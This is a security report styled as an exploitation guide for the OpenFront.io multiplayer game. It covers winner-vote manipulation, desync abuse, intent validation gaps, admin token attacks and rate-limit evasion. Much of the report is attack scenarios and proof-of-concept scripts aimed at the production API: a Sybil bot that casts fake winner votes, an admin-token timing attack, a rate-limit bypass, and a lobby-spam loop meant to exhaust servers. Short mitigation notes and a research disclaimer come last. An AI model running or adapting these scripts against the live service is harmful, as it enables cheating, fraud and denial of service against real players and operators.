# OpenFront.io Security Vulnerabilities & Exploitation Guide

**Author**: Security Assessment
**Date**: 2025-11-14
**Status**: CRITICAL - Multiple High-Severity Vulnerabilities Identified

---

## Executive Summary

This document outlines critical security vulnerabilities discovered in the OpenFront.io multiplayer strategy game. These vulnerabilities allow malicious players to:
- Manipulate game state client-side
- Bypass server validation
- Gain unfair advantages through coordinated attacks
- Manipulate winner determination
- Exploit race conditions
- Circumvent authentication and authorization controls

**SEVERITY RATING: CRITICAL** ⚠️

---

## Table of Contents

1. [Architecture Overview](#architecture-overview)
2. [Critical Vulnerabilities](#critical-vulnerabilities)
3. [Exploitation Scenarios](#exploitation-scenarios)
4. [Proof of Concept Code](#proof-of-concept-code)
5. [Impact Assessment](#impact-assessment)

---

## Architecture Overview

### Client-Server Model
The game uses a **deterministic client-server architecture** where:
- Server sends **intents** (player actions) to all clients each turn
- **Clients independently execute** game logic locally
- **Hash validation** is the primary anti-cheat mechanism
- Winner determination is based on **client-side voting**

### Key Weakness
**The server trusts clients to report accurate game state** including winner determination and statistics.

---

## Critical Vulnerabilities

### 🔴 VULNERABILITY #1: Winner Voting Manipulation
**Location**: `src/server/GameServer.ts:816-858`
**Severity**: CRITICAL
**Type**: Client-Side Trust / Voting Manipulation

#### Description
The game winner is determined by **client voting** rather than server-side game state validation. Clients send a `ClientSendWinnerMessage` with:
- Winner player/team ID
- All player statistics (client-computed)

The server accepts the **first winner report that receives majority votes** based on IP addresses.

#### Vulnerable Code
```typescript
// GameServer.ts:816
private handleWinner(client: Client, clientMsg: ClientSendWinnerMessage) {
  // Only checks: not out of sync, not kicked, no existing winner
  if (
    this.outOfSyncClients.has(client.clientID) ||
    this.kickedClients.has(client.clientID) ||
    this.winner !== null ||
    client.reportedWinner !== null
  ) {
    return;
  }
  client.reportedWinner = clientMsg.winner;

  // Voting by IP
  const winnerKey = JSON.stringify(clientMsg.winner);
  if (!this.winnerVotes.has(winnerKey)) {
    this.winnerVotes.set(winnerKey, { ips: new Set(), winner: clientMsg });
  }
  const potentialWinner = this.winnerVotes.get(winnerKey)!;
  potentialWinner.ips.add(client.ip);

  // Majority vote wins
  if (potentialWinner.ips.size * 2 < activeUniqueIPs.size) {
    return;
  }

  // Winner accepted!
  this.winner = potentialWinner.winner;
  this.archiveGame();
}
```

#### Exploitation Method
**Solo Attack:**
1. Modify client-side game logic to **report yourself as winner** before actually winning
2. Send winner message early with inflated stats
3. If you're the only player or control >50% IPs, you win

**Coordinated Attack (Sybil):**
1. Create multiple accounts on different IPs (VPNs, proxies, cloud instances)
2. All join same game
3. All modified clients report the same winner at game start
4. Achieve majority vote (>50% IPs)
5. Game archives immediately with fake winner

**Team Mode Exploitation:**
1. In team games, coordinate with 1+ teammates
2. All report your team as winner immediately
3. Majority achieved faster than legitimate players can finish

#### Impact
- **False victories recorded** in permanent database
- **Leaderboard manipulation**
- **Stats farming** (report inflated kill counts, territory ownership)
- **Game economy disruption** if any rewards are tied to wins

---

### 🔴 VULNERABILITY #2: Game State Desync Tolerance
**Location**: `src/server/GameServer.ts:717-814`
**Severity**: HIGH
**Type**: Hash Validation Bypass

#### Description
The anti-cheat mechanism checks client game state hashes every 10 turns. However:
- **Checks only happen every 10 turns** (not every turn)
- If **≥50% of clients are out of sync**, the server assumes **all clients are wrong**
- Out-of-sync clients can still **vote for winner**

#### Vulnerable Code
```typescript
// GameServer.ts:806
// If half clients out of sync assume all are out of sync.
if (outOfSyncClients.length >= Math.floor(this.activeClients.length / 2)) {
  outOfSyncClients = this.activeClients;
}
```

#### Exploitation Method
**Coordinated Desync Attack:**
1. Attacker controls ≥50% of clients in a game
2. All modified clients use **same modified game logic** (e.g., infinite resources)
3. All modified clients compute **same modified hash**
4. Server sees majority with one hash, minority (legitimate players) with different hash
5. Server marks **legitimate players as desynced**, not attackers
6. Attackers continue playing with cheats enabled

**Timing Window Exploit:**
1. Game state only checked every **10 turns**
2. Between checks (turns 1-9, 11-19, etc.), client can:
   - Manipulate local game state
   - Send legitimate intents based on cheated state
   - Sync hash at turn 10, 20, 30...
3. If cheat is **subtle** (e.g., slightly boosted income), hash may match or be close enough

#### Impact
- **Resource cheating** (infinite gold, troops)
- **Vision hacks** (see all fog of war)
- **Perfect prediction** of enemy moves
- **Coordinated cheating rings** can dominate public games

---

### 🔴 VULNERABILITY #3: Intent Validation Gaps
**Location**: `src/server/GameServer.ts:240-294`, `src/core/Schemas.ts`
**Severity**: MEDIUM-HIGH
**Type**: Insufficient Server-Side Validation

#### Description
While intents are validated by **Zod schemas**, the server does **not validate**:
- Whether the player has sufficient resources for the intent
- Whether the game state allows the action (e.g., attacking a tile you don't border)
- Whether cooldowns have expired

**All validation happens CLIENT-SIDE**. Server just forwards intents to all clients.

#### Vulnerable Code
```typescript
// GameServer.ts:241
case "intent": {
  if (clientMsg.intent.clientID !== client.clientID) {
    this.log.warn(`client id mismatch`);
    return;
  }
  // Only checks clientID matches
  // NO validation of resources, game state, or rules
  this.addIntent(clientMsg.intent);
  break;
}
```

#### Exploitation Method
**Modified Client Attack:**
1. Modify client to send **impossible intents**:
   ```javascript
   // Donate 999999999 gold to yourself (if bug allows)
   sendIntent({
     type: "donate_gold",
     clientID: myID,
     recipient: myID,
     gold: 999999999
   });

   // Attack from non-existent tile
   sendIntent({
     type: "attack",
     clientID: myID,
     targetID: enemyID,
     troops: 999999999
   });

   // Build units with no gold
   sendIntent({
     type: "build_unit",
     clientID: myID,
     unit: "MissileSilo",
     tile: enemyCapital
   });
   ```

2. Other clients **execute these intents**:
   - If other clients are unmodified, they'll reject invalid intents
   - But **attacker's client** accepts them
   - **Hash mismatch** occurs
   - If attacker has ≥50% clients (Vuln #2), they win

**Resource Duplication:**
- Check if donation intents can create resources:
  ```typescript
  // DonateGoldExecution.ts:32-33
  if (this.sender.canDonateGold(this.recipient) &&
      this.sender.donateGold(this.recipient, this.gold)) {
  ```
- `canDonateGold` checks alliance, cooldown
- But `donateGold` just does: `removeGold(amt)` then `recipient.addGold(amt)`
- If `removeGold` returns less than requested (insufficient funds), **recipient still gets original amount**
- Potential for **gold duplication** if `removeGold` fails silently

#### Impact
- **Resource manipulation**
- **Invalid moves** in modified clients
- **Desync farming** to trigger Vuln #2
- **Economy breaking** if duplication bugs exist

---

### 🟡 VULNERABILITY #4: Public Game Creation Authorization Bypass
**Location**: `src/server/Worker.ts:130-138`
**Severity**: MEDIUM
**Type**: Authentication Bypass

#### Description
Creating **public games** requires an admin token via custom header. However:
- Token is compared using **simple string equality**
- No rate limiting on failed attempts
- Header name is **configurable** (default: `X-Admin-Key`)
- Token stored in **environment variable** (may leak in logs, error messages)

#### Vulnerable Code
```typescript
// Worker.ts:130-138
if (
  gc?.gameType === GameType.Public &&
  req.headers[config.adminHeader()] !== config.adminToken()
) {
  log.warn(`cannot create public game ${id}, incorrect admin token`);
  return res.status(401).send("Unauthorized");
}
```

#### Exploitation Method
**Token Extraction:**
1. **Error Message Leakage**: Trigger errors that might leak env vars
2. **Timing Attack**: Measure response time for different tokens (though simple equality makes this hard)
3. **Log Files**: If attacker gains read access to logs/env
4. **Default Tokens**: Check if developers use common defaults (`ADMIN_TOKEN=admin`, etc.)

**Unauthorized Public Game Creation:**
1. Obtain admin token (via above methods)
2. Create custom public games:
   ```bash
   curl -X POST https://api.openfront.io/w0/api/create_game/GAMEID \
     -H "X-Admin-Key: $ADMIN_TOKEN" \
     -H "Content-Type: application/json" \
     -d '{
       "gameType": "Public",
       "infiniteGold": true,
       "infiniteTroops": true,
       "donateGold": true,
       "donateTroops": true
     }'
   ```
3. Create **cheat lobbies** where legitimate players join thinking it's normal
4. Dominate game with infinite resources

#### Impact
- **Server resource exhaustion** (create thousands of public games)
- **Matchmaking disruption**
- **Player experience degradation** (joining rigged games)

---

### 🟡 VULNERABILITY #5: Rate Limiting Bypass via Worker Routing
**Location**: `src/server/Worker.ts:102-106`, `nginx.conf`
**Severity**: MEDIUM
**Type**: Rate Limiting Evasion

#### Description
Rate limiting is applied **per worker process** (20 req/sec/IP), but:
- Multiple workers exist (default: 41 workers)
- Each worker has independent rate limit
- Nginx routes by path: `/w0/`, `/w1/`, ... `/w40/`

#### Exploitation Method
**Distributed Request Attack:**
1. Send requests to all worker endpoints:
   ```bash
   for i in {0..40}; do
     curl https://api.openfront.io/w$i/api/game/GAMEID &
   done
   ```
2. Effective rate: **41 workers × 20 req/s = 820 req/s** from single IP
3. Bypass intended rate limit

#### Impact
- **API abuse**
- **Game info scraping** at high speed
- **Denial of Service** potential

---

### 🟡 VULNERABILITY #6: Lobby Creator Privilege Escalation
**Location**: `src/server/GameServer.ts:256-289`
**Severity**: MEDIUM
**Type**: Authorization Flaw

#### Description
In private games, the **lobby creator** can kick players via WebSocket intent. However:
- `LobbyCreatorID` is set when game is created
- If creator **disconnects and reconnects**, they retain creator privileges
- In edge cases, `creatorClientID` query parameter might be **spoofable** in API call

#### Vulnerable Code
```typescript
// GameServer.ts:258-269
case "kick_player": {
  const authenticatedClientID = client.clientID;

  // Check if the authenticated client is the lobby creator
  if (authenticatedClientID !== this.LobbyCreatorID) {
    this.log.warn(`Only lobby creator can kick players`);
    return;
  }

  this.kickClient(clientMsg.intent.target);
  return;
}
```

#### Exploitation Method
**Griefing Attack:**
1. Create private game (become creator)
2. Wait for players to join
3. Kick all players right before victory
4. Win game solo

**Race Condition:**
1. If `creatorClientID` is passed as query param:
   ```
   POST /api/create_game/GAMEID?creatorClientID=ATTACKER_ID
   ```
2. Attacker might be able to **forge creator status**

#### Impact
- **Griefing** in private games
- **Trust degradation** in community

---

### 🟡 VULNERABILITY #7: Anonymous User Bypass
**Location**: `src/server/Worker.ts:348-354`
**Severity**: LOW-MEDIUM
**Type**: Access Control Weakness

#### Description
If `allowedFlares` is **undefined** (not explicitly set), **anonymous users** can join games:

```typescript
// Worker.ts:348-354
if (claims === null) {
  if (allowedFlares !== undefined) {
    log.warn("Unauthorized: Anonymous user attempted to join game");
    ws.close(1002, "Unauthorized");
    return;
  }
}
```

#### Exploitation Method
1. If game is misconfigured (no `allowedFlares` set), anonymous users join
2. Anonymous users can:
   - Spam usernames
   - Avoid bans (no persistent ID)
   - Create multiple fake players

#### Impact
- **Identity evasion**
- **Ban circumvention**
- **Spam and griefing**

---

### 🟢 VULNERABILITY #8: IP Anonymization May Be Insufficient
**Location**: Throughout server code
**Severity**: LOW
**Type**: Privacy / GDPR Concern

#### Description
Server uses `ip-anonymize` library to mask IP addresses in logs. However:
- IP is used for **rate limiting**
- IP is used for **winner vote counting**
- Anonymized IPs still logged and stored

#### Exploitation Method
**IP Spoofing (if behind proxy):**
1. Send requests with forged `X-Forwarded-For` header
2. If proxy doesn't sanitize, attacker controls IP seen by server
3. Bypass IP-based rate limits and vote manipulation detection

#### Impact
- **Privacy violations** (GDPR)
- **IP-based circumvention**

---

## Exploitation Scenarios

### 🎯 Scenario 1: "The False Champion"
**Objective**: Gain #1 leaderboard position without playing legitimately

**Steps**:
1. Create 10 VPS instances across different IPs
2. Write modified client that reports pre-determined winner at game start
3. Create private game
4. All 10 instances join
5. All report Player 1 as winner with max stats (99999 kills, 100% territory)
6. Game archives immediately
7. Repeat 1000 times
8. Player 1 now has 1000 wins with perfect stats

**Detection Probability**: LOW (games finish instantly, look like disconnects)

---

### 🎯 Scenario 2: "The Resource Wizard"
**Objective**: Play with infinite resources in public games

**Steps**:
1. Modify client game logic:
   ```javascript
   // In PlayerImpl.ts
   removeGold(toRemove: Gold): Gold {
     return toRemove; // Always return full amount, don't deduct
   }
   addGold(toAdd: Gold): void {
     this._gold += toAdd * 1000n; // Multiply income by 1000
   }
   ```
2. Modify hash computation to hide cheats
3. Join public game
4. Build massive army turn 1
5. Dominate game

**Detection Probability**: MEDIUM (will desync if solo, LOW if with colluders)

---

### 🎯 Scenario 3: "The Ghost Army"
**Objective**: Attack from impossible locations

**Steps**:
1. Modify client to allow attacks from any tile you own
2. Attack enemy capital from your side of map
3. Bypass strategic chokepoints
4. Other clients may reject or desync, but attacker sees win

**Detection Probability**: HIGH (will desync quickly)

---

### 🎯 Scenario 4: "The DDoS by Lobby Spam"
**Objective**: Disrupt game service

**Steps**:
1. Obtain admin token (social engineering, leaked configs, etc.)
2. Script to create 1000s of public games:
   ```python
   for i in range(10000):
       requests.post(
           f"https://api.openfront.io/w{i%41}/api/create_game/{generate_id()}",
           headers={"X-Admin-Key": admin_token},
           json={"gameType": "Public", ...}
       )
   ```
3. Server resources exhausted
4. Legitimate players can't join games

**Detection Probability**: HIGH (obvious in monitoring)

---

### 🎯 Scenario 5: "The IP Vote Brigade"
**Objective**: Rig winner in legitimate game

**Steps**:
1. Attacker + 2 friends join public FFA (5 players total)
2. Friends play normally to avoid early desync
3. Near end of game when attacker is losing, all 3 modified clients report attacker as winner
4. 3 IPs vote for attacker, 2 vote legit
5. Attacker wins with 3/5 = 60% vote

**Detection Probability**: MEDIUM (suspicious if stats don't match reported winner)

---

## Proof of Concept Code

### PoC #1: Modified Client - Winner Injection
```javascript
// In client Transport.ts or LocalServer.ts
// Inject fake winner message

function sendFakeWinner() {
  const fakeStats = {
    [myClientID]: {
      tilesOwned: 999,
      troopsLost: 0,
      troopsKilled: 999999,
      // ... all inflated stats
    },
    // ... other players with loss stats
  };

  const winnerMsg = {
    type: "winner",
    winner: ["player", myClientID],
    allPlayersStats: fakeStats
  };

  // Send to server
  this.socket.send(JSON.stringify(winnerMsg));
}

// Call at game start
setTimeout(() => sendFakeWinner(), 5000);
```

---

### PoC #2: Hash Synchronization for Modified Game
```javascript
// Modify hash computation to match colluders

// In game state execution, inject deterministic modifier
function calculateStateHash(gameState) {
  // Original hash
  let hash = originalHashFunction(gameState);

  // If we're cheating, XOR with known value all colluders use
  if (CHEATING_MODE) {
    hash ^= 0xDEADBEEF; // Secret cheat signature
  }

  return hash;
}

// All colluding clients use same CHEATING_MODE flag and XOR value
// Their hashes will match each other, legitimate players' won't
```

---

### PoC #3: Infinite Resource Exploit
```typescript
// In PlayerImpl.ts - modify the removeGold/removeTroops methods

removeGold(toRemove: Gold): Gold {
  // EXPLOIT: Return full amount without actually removing
  if (EXPLOIT_ENABLED) {
    return toRemove; // Claim we removed it, but don't
  }

  // Original logic
  const actualRemoved = minInt(this._gold, toRemove);
  this._gold -= actualRemoved;
  return actualRemoved;
}

// Now when building units, gold is never deducted
// But other clients will deduct normally
// Need hash sync exploit (PoC #2) to avoid detection
```

---

### PoC #4: Admin Token Extraction via Timing
```python
import requests
import time

def timing_attack(base_url, header_name, charset):
    """
    Attempt to extract admin token via timing attack
    (NOTE: Simple equality makes this hard, but worth trying)
    """
    token = ""

    while True:
        best_char = None
        best_time = 0

        for char in charset:
            test_token = token + char

            start = time.perf_counter()
            resp = requests.post(
                f"{base_url}/api/create_game/test123",
                headers={header_name: test_token},
                json={"gameType": "Public"}
            )
            elapsed = time.perf_counter() - start

            if elapsed > best_time:
                best_time = elapsed
                best_char = char

        if best_char is None:
            break

        token += best_char
        print(f"Found: {token}")

    return token

# Usage
token = timing_attack(
    "https://api.openfront.io/w0",
    "X-Admin-Key",
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
)
```

---

### PoC #5: Rate Limit Bypass via Worker Distribution
```python
import requests
from concurrent.futures import ThreadPoolExecutor

def bypass_rate_limit(game_id, num_workers=41):
    """
    Distribute requests across all workers to bypass rate limit
    """
    base_url = "https://api.openfront.io"

    def fetch_from_worker(worker_id):
        url = f"{base_url}/w{worker_id}/api/game/{game_id}"
        return requests.get(url)

    with ThreadPoolExecutor(max_workers=num_workers) as executor:
        # Send requests to all workers simultaneously
        futures = [executor.submit(fetch_from_worker, i) for i in range(num_workers)]
        results = [f.result() for f in futures]

    return results

# Achieve 820 requests/sec from single IP instead of 20
for _ in range(100):
    bypass_rate_limit("TEST_GAME")
```

---

### PoC #6: Sybil Attack for Winner Vote Manipulation
```python
import asyncio
import websockets
import json

async def colluding_client(worker_url, game_id, target_winner):
    """
    Client that votes for predetermined winner
    """
    uri = f"wss://api.openfront.io/{worker_url}"

    async with websockets.connect(uri) as websocket:
        # Join game
        await websocket.send(json.dumps({
            "type": "join",
            "gameID": game_id,
            "clientID": generate_id(),
            "token": get_token(),
            "username": f"Bot{random.randint(1000, 9999)}",
            "lastTurn": 0
        }))

        # Wait a bit (appear legitimate)
        await asyncio.sleep(10)

        # Send winner vote
        await websocket.send(json.dumps({
            "type": "winner",
            "winner": ["player", target_winner],
            "allPlayersStats": generate_fake_stats(target_winner)
        }))

        await websocket.recv()

async def sybil_attack(game_id, target_winner, num_bots=10):
    """
    Launch multiple colluding clients from different IPs
    """
    # Use different workers to get different IPs (if behind load balancer)
    workers = [f"w{i}" for i in range(num_bots)]

    tasks = [
        colluding_client(worker, game_id, target_winner)
        for worker in workers
    ]

    await asyncio.gather(*tasks)

# Usage
asyncio.run(sybil_attack("GAME123", "ATTACKER_ID", 10))
```

---

## Impact Assessment

### Financial Impact
- **Leaderboard Manipulation**: If any prizes/rewards tied to ranking
- **Server Costs**: Resource exhaustion attacks increase hosting costs
- **Reputation Damage**: Players quit if cheating is rampant

### Game Economy Impact
- **Stats Inflation**: Makes legitimate achievements meaningless
- **Player Retention**: Legitimate players leave when facing cheaters
- **Community Trust**: Erodes player confidence in fairness

### Technical Impact
- **Database Pollution**: False records corrupt analytics
- **Archive Storage**: Fake games consume storage
- **Monitoring Difficulty**: Hard to distinguish legitimate from fake data

### Legal/Compliance Impact
- **GDPR Violations**: IP logging and anonymization concerns
- **Terms of Service**: Cheating may violate ToS, but enforcement difficult
- **Data Integrity**: False records may violate data accuracy obligations

---

## Detection Challenges

### Why These Exploits Are Hard to Detect

1. **Client-Server Trust Model**: Server trusts client-computed game state
2. **Deterministic Execution**: Hard to distinguish modified client from legitimate desync
3. **Coordinated Attacks**: Multiple colluding clients look like legitimate gameplay
4. **Encrypted WebSocket**: Can't easily inspect traffic for anomalies
5. **No Server-Side Game State**: Server doesn't maintain authoritative game state to compare against

### Current Detection Mechanisms
- **Hash Validation**: Only every 10 turns, can be synced among colluders
- **Out-of-Sync Marking**: Assumes minority is wrong, fails with ≥50% attackers
- **Vote Counting**: Relies on IP diversity, bypassed with VPNs/proxies
- **Schema Validation**: Only checks message structure, not game logic validity

---

## Mitigation Recommendations

**NOTE**: These are the patches needed to fix the vulnerabilities. For now, the report focuses on exploitation.

### Critical Priority
1. **Server-Side Winner Validation**
   - Server must maintain authoritative game state
   - Validate winner determination server-side
   - Don't trust client-reported stats

2. **Server-Side Intent Validation**
   - Validate resource availability before accepting intents
   - Check game rules (attack distance, building requirements, cooldowns)
   - Reject impossible actions

3. **Improved Anti-Cheat**
   - Hash check every turn (not every 10)
   - Server-side game state simulation
   - Anomaly detection (impossible resource growth, instant building, etc.)

### High Priority
4. **Admin Token Security**
   - Use strong, randomly generated tokens
   - Implement token rotation
   - Add rate limiting on failed admin auth attempts
   - Use time-based tokens (JWT) instead of static secrets

5. **Rate Limiting Consolidation**
   - Implement rate limiting at nginx level (before worker routing)
   - Shared rate limit state across all workers (Redis)

### Medium Priority
6. **Lobby Creator Validation**
   - Cryptographically sign creator ID
   - Validate creator status on every kick attempt
   - Implement audit logs for kicks

7. **Anonymous User Controls**
   - Require authentication for public games
   - Implement IP-based throttling for anonymous users
   - Add CAPTCHA for registration

---

## Conclusion

The OpenFront.io game architecture has **fundamental security flaws** stemming from its client-side trust model. While the deterministic execution design is elegant, it opens multiple attack vectors that are **trivially exploitable** by anyone with basic programming skills.

**The most critical vulnerability (Winner Voting Manipulation)** can be exploited to completely invalidate the game's competitive integrity and leaderboard system.

**Immediate action is required** to implement server-side game state validation and winner determination.

---

## Appendix: Testing Environment Setup

### Setting Up a Test Environment

To test these exploits safely without impacting real players:

1. **Clone Repository**
   ```bash
   git clone https://github.com/yourusername/OpenFrontIO.git
   cd OpenFrontIO
   ```

2. **Modify Client Code**
   - Edit `src/client/Transport.ts` for WebSocket manipulation
   - Edit `src/core/game/PlayerImpl.ts` for resource manipulation
   - Edit `src/core/GameRunner.ts` for hash computation changes

3. **Run Local Server**
   ```bash
   npm install
   npm run build
   npm run server
   ```

4. **Run Modified Clients**
   - Open multiple browser tabs with modified client
   - Use `localStorage` to set different client IDs
   - Coordinate winner reports

5. **Monitor Server Logs**
   ```bash
   tail -f logs/server.log
   ```

---

**END OF REPORT**

*This document is intended for security research and defensive purposes only. Exploitation of these vulnerabilities against the production system may violate terms of service and applicable laws.*
